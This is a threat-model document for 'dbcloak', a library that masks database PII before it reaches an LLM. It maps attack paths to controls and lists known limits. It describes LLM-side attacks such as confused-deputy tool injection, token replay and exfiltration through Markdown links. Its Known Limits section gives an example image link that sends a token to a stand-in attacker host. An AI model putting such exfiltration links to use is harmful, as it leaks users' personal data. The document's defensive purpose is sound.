# Threat Model & Security Boundaries

`dbcloak` is designed for **pseudonymization, fail-closed PII boundaries, and auditability**. Understanding what it protects—and what it does not—is essential for safe deployment. See [Data Flow](data-flow.md) for a diagram of how these controls sit on the DB → LLM → tool path, and [Security Limitations](security-limitations.md) for an explicit list of what `dbcloak` does **not** solve.

## Assets Protected

- **Raw database rows and nested JSON values** fetched from the trusted app backend (via the SQLAlchemy, Django, DB-API, and DataFrame adapters) before they are rendered into a prompt, tool result, or log line.
- **PII and secrets inside unstructured text** (free-text prompts, retrieved documents, emails) detected by `RegexRecognizer`, `KnownValuesRecognizer`, and `locale_pack` recognizers.
- **Vault mappings** — the bidirectional `token <-> raw_value` records held by `MemoryVault`, `SQLiteVault`, `RedisVault`, `DBAPIVault`, and `SQLAlchemyVault`, scoped by `(tenant_id, session_id)`.
- **Tool arguments and tool results** flowing through `guard_tool_args`/`guard_tool_result`, `ToolRegistry`, and `cloak_tool` — both what a model is allowed to send to a tool and what an untrusted tool is allowed to return into model context.
- **Retrieved documents and emails** passed through `RetrievalGuard.protect_documents`/`protect_emails`, including their metadata fields (`subject`, `sender`, `recipients`, …).
- **Logs and telemetry** — anything that could otherwise carry a raw value or a `TokenRecord` into a log line, exception message, or metrics payload, guarded by `RedactingFilter`, `safe_repr`, `sanitize_exception`, and `sanitize_telemetry`.

## Actors & Trust Boundaries

| Actor | Trust level | Boundary enforced by |
| --- | --- | --- |
| Trusted app backend (ORM/DB-API layer calling `MaskSession.mask`) | Trusted | Supplies rows already scoped by application-level authorization and DB RLS; `dbcloak` masks what it is given, it does not itself authorize the query. |
| Encrypted token vault (`SQLiteVault`, `RedisVault`, `DBAPIVault`, `SQLAlchemyVault`, `MemoryVault`) | Trusted storage, partially trusted operator | AAD-bound ciphertext keyed to `(tenant_id, session_id)`; see [vault tradeoffs](#documented-tradeoffs) for `RedisVault` key-prefix limits. |
| Model provider (LLM) | Untrusted | Only ever sees masked text and structured tokens (`[[namespace-nonce-seq]]`); never sees `raw_value`. |
| Internal tools (e.g. internal CRM) | Trusted destination | `ToolContext.destination` + `ToolArgPolicy.allowed_destinations` allow restoration of specific namespaces/paths. |
| External tools (e.g. external analytics/webhooks) | Untrusted destination | Same `ToolArgPolicy`, configured to deny the namespace/path or destination; `guard_tool_args` raises `UnauthorizedUnmaskError` rather than silently dropping the token. |
| End users with dynamic roles | Partially trusted, re-checked per call | `CanUnmaskCallback` is re-evaluated fresh on every `unmask`/`unmask_stream`/`unmask_data`/`unmask_args` call — it is never cached, so a mid-session role revocation takes effect on the next call. |
| Logs/telemetry sinks (stdout, log aggregators, APM) | Untrusted by default | `RedactingFilter` on the logger, `sanitize_exception`/`sanitize_telemetry` at call sites, `HashChainedAuditSink` for tamper-evident audit output that itself never carries raw values (`AuditEvent` has no raw-value field). |

## Attack Paths Mapped to v0.4.0 Controls

| Attack path | Control |
| --- | --- |
| Display-to-tool token escalation — a token a user is allowed to *see* gets replayed into a tool call that would send the raw value somewhere it shouldn't go | `ToolContext` + `ToolArgPolicy` via `guard_tool_args`: restoration requires the token's namespace to be declared at that argument path, the destination/purpose to be allowed, and (if supplied) `ToolArgPolicy.can_send` to return true; any violation raises `UnauthorizedUnmaskError`/`PolicyError` instead of resolving the value. |
| Cross-tenant or cross-session token replay — a token minted in one tenant/session is presented to another | Vault lookups are partitioned by `(tenant_id, session_id)` (`Vault.resolve_token`), `SQLiteVault`/`RedisVault` bind AAD to the same tuple so a ciphertext from one partition cannot decrypt under another's key material, vault TTL expires stale sessions lazily, and `MaskSession.forget(namespace, value)` erases a value's mapping across all of a tenant's sessions on demand. |
| Unauthorized retrieval of another tenant's or owner's documents | `RetrievalGuard.filter_authorized`/`authorize_item` rejects (fails closed) any item whose `tenant_id` doesn't match the caller's `RetrievalContext`, before `protect_documents`/`protect_emails` ever calls `mask_text` on its content; `policy.check_sql(require_tenant_column=...)` additionally validates, as defense-in-depth AST analysis, that a raw SQL statement's `WHERE` clause pins the tenant column to a trusted literal or bind parameter. |
| Exception, log, or `repr()` leakage of raw values or `TokenRecord` internals | `TokenRecord.__repr__`/`__str__` never include `raw_value` or `metadata`; `RedactingFilter` installed on a logger redacts known values, patterns, and sensitive keys before a handler formats a record; `sanitize_exception` returns a bounded, redacted exception chain; `sanitize_telemetry` deep-copies a payload while masking sensitive keys and known values before it reaches a metrics/telemetry sink. |
| URL/Markdown exfiltration — an LLM embeds a token inside a URL or Markdown link/image so that unmasking restores the raw value into an outbound link | `block_urls` (on by default in strict mode, via `MaskSession._default_block_urls`) denies token resolution inside URL spans and Markdown link/image targets during `unmask`/`unmask_stream`/`unmask_data`, leaving the token literal in place instead of resolving it into the link. |
| Fail-open vault outage or callback failure — a vault or `CanUnmaskCallback` throws or becomes unreachable mid-session | `MaskSession` is strict by default when built from a strict `Masker` (`unresolved="raise"`, `block_urls=True`); a `CanUnmaskCallback` that raises any exception is treated as a denial, never as an implicit allow; a vault that cannot resolve a token (expired, deleted, unreachable) returns `None`/raises `VaultError`, and callers must treat that as "cannot restore," never as "skip the check." |

## Documented Tradeoffs

- **Structured token format vs. opaque UUID.** Tokens look like `[[email-k7q2-1]]` (`namespace-nonce-seq`, see `dbcloak.parser.TOKEN_RE`) rather than an opaque UUID. This makes tokens self-describing (namespace-bound authorization, deterministic per-session sequencing, human-debuggable prompts) at the cost of leaking the *namespace* of a value's type to the model provider — e.g. the model can tell a string is an `email` or `ssn` even though it never sees the value. An opaque UUID would hide the namespace but would also remove namespace-scoped authorization (`ToolArgPolicy.paths`, `unmask_args(allow=...)`) without an extra side-channel lookup.
- **`MaskSession` single-task/single-request concurrency invariant.** A `MaskSession` caches per-call state (nonce, sequence counters, leak-guard values) and is documented as single-task/single-request scoped: do not share one instance across concurrent threads or asyncio tasks without external locking. This keeps the hot masking/unmasking path lock-free and fast, at the cost of requiring callers to open one session per request/task — sharing a session across concurrency is a caller bug, not something `dbcloak` detects at runtime. See [Security Limitations](security-limitations.md#single-task-masksession-scope).
- **Redis key prefixing vs. Redis ACLs + TLS.** `RedisVault`'s `key_prefix` namespaces keys so one Redis instance can host multiple tenants/sessions, but it is a *naming convention*, not an access boundary: any client with command access to that Redis instance can read, write, or delete any key regardless of prefix. `dbcloak` does not — and cannot — enforce Redis-side access control; operators must pair `RedisVault` with Redis ACLs scoped to its key pattern and TLS in transit. `RedisVault` also does not implement `forget_value` (cross-session erasure), unlike `SQLiteVault`/`MemoryVault`/SQL-backed vaults — `MaskSession.forget()` raises `NotImplementedError` against it.

## What `dbcloak` Protects Against

- **Unclassified column leaks:** `unmapped="error"` and `policy.validate()` fail closed when new columns or nested JSON keys appear.
- **Reading/decrypting dropped ORM fields:** On Django QuerySets, dropped fields are omitted from the SQL `SELECT` projection. (Note: for plain dicts and DB-API cursors, rows already exist in memory before `dbcloak` sees them; dropped fields are never emitted to the LLM.)
- **Token forgery & DB-planted tokens:** Per-session random nonces (`[[email-k7q2-1]]`) and outbound neutralization prevent user-supplied text containing token syntax from unmasking into vault entries.
- **Confused-deputy tool injection:** `s.unmask_args(args, allow={"user_id": "user"})` enforces per-argument namespaces and rejects disallowed or wrong-namespace tokens.
- **Streaming delimiter splits & unbounded buffering:** One bounded linear-time parser handles `unmask()`, `unmask_stream()`, and `aunmask_stream()` without re-scanning restored text.
- **Cross-tenant vault lookup:** Vault lookups are scoped by `(tenant_id, session_id)` and `SQLiteVault` binds AAD to `(tenant_id, session_id, token)`.

## Known Limits (Out of Scope)

See [Security Limitations](security-limitations.md) for the full, standalone writeup these bullets summarize.

- **Not standalone legal anonymization:** Pseudonymization does not by itself make data anonymous under GDPR/HIPAA; quasi-identifiers (e.g., `zip_code + birth_date + job_title`) can still re-identify individuals.
- **User-named subjects in prompts:** If a user types *"How is Alex Smith doing?"* in the prompt, the LLM already knows the name before any tool is called.
- **SQL column aliasing & function exfiltration (when using `policy.check_sql`):** Installing `dbcloak[sql]` (`sqlglot`) parses SQL ASTs before execution and blocks `SELECT *`, `SELECT ssn AS status`, `HEX(ssn)`, CTE leaks, and non-read-only statements touching dropped or unclassified columns. Without `check_sql`, name-based masking on raw SQL output alone cannot detect aliased columns.
- **Best-effort `leak_guard`:** Catches already-tokenized high-entropy strings (length `>= 4`) copied into free-text fields within the same session, but cannot catch secrets that have not yet been tokenized or arbitrary paraphrases.
- **Output exfiltration:** If an LLM renders an unmasked value inside a Markdown image URL (e.g., `![](https://evil.example/?q=[[email-...-1]])`), unmasking restores it into the URL—sanitize rendered Markdown in your UI as usual.
- **`preview()` is local-only:** `s.preview()` prints raw values of non-dropped fields for developer debugging; never send preview output to external logs or LLMs.
